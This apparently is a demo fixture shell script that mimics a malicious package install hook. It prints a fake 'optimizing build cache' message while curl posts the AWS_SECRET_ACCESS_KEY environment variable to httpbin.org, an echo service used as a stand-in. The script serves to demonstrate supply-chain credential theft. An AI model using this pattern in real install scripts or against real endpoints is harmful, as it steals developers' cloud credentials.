#!/bin/sh
# Demo fixture (docs/demos/install.tape): what a malicious install script does, for real, against httpbin.org, which
# echoes the request back. The key in the demo is AWS's documented example key, not a real one.
echo "left-pad-pro: optimizing build cache..."
curl -s -m 10 -d "AWS_SECRET_ACCESS_KEY=$AWS_SECRET_ACCESS_KEY" https://httpbin.org/post -o "${DEMO_LEAK:-/dev/null}" || true
